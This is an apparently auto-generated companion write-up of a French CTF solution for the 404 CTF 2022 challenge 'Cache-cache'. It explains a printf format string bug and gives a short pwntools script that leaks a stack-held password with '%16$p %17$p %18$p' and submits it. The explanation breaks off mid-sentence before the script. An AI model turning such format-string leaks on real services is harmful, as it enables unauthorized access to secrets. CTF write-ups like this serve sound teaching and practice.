# Cache-cache

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5B211D064425248E`
> Repository: apoirrier/CTFs-writeups
> Original path: 404CTF2022/Pwn/CacheCache.md
> Source: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/404CTF2022/Pwn/CacheCache.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `format_string`
**Platform:** 404 CTF 2022
**Difficulty:** 

## Description

Je reverse le binaire avec Ghidra et j'obtiens la partie de main qui est intéressante (j'ai rajouté quelques commentaires pour faciliter la compréhension): On voit donc qu'un mot de passe est généré de manière pseudo-aléatoire, puis on nous demande notre nom, et celui-ci est affiché, puis on doit entrer le mot de passe qui a été généré aléatoirement. Je vois deux vulnérabilités ici: 1) c'est un générateur pseudo-aléatoire qui est utilisé, et le temps est utilisé comme graine. On peut donc probablement tenter de se synchroniser avec le serveur pour générer le même mot de passe; 2) On contrôle le nom d'utilisateur, et celui-ci est affiché en utilisant printf(auStack136) plutôt que print("%s", auStack136). Il s'agit d'une format string vulnerability. Je pars plutôt sur la solution 2 qui permet de ne pas avoir à se synchroniser avec le serveur (qui demanderait un petit brute force).

## Concept

Reproduce the documented solution for Cache-cache and recover the flag.

## Objective

Reproduce the documented solution for Cache-cache and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 1/1 snippets parsed; none executed.

## Indicators

- Solution

## Tools

netcat, python, pwntools, gdb, ghidra

## Phases

### exploitation: Solution

Je cherche donc à afficher le secret qui a été généré précédemment (et qui est sur la stack). Pour ce faire, je lance gdb pour savoir à quel offset de ma stack il se trouve. Je mets un breakpoint sur printf (pour m'arrêter juste avant la vulnérabilité), et je rentre comme nom d'utilisateur %p %p %p %p %p %p %p pour afficher le début de la stack. Puis avant le printf, j'affiche la stack avec x/40wx $rsp, et je laisse le programme tourner pour afficher le début de la stack. Et là je vois que le 6e

```python
from pwn import *

sh = remote("challenge.404ctf.fr", 31946)

sh.recvuntil(b":")
sh.sendline("%16$p %17$p %18$p")

sh.recvuntil(b"Bonjour ")
leaked = [int(x, 16) for x in sh.recvline().decode().split(" ")]
password = b"".join(x.to_bytes(8, "little") for x in leaked)
sh.recvuntil(b"passe?")
sh.sendline(password)
sh.interactive()
```

## Source

- Repository: `apoirrier/CTFs-writeups`
- Path: `404CTF2022/Pwn/CacheCache.md`
- Commit: `ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc`
- URL: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/404CTF2022/Pwn/CacheCache.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
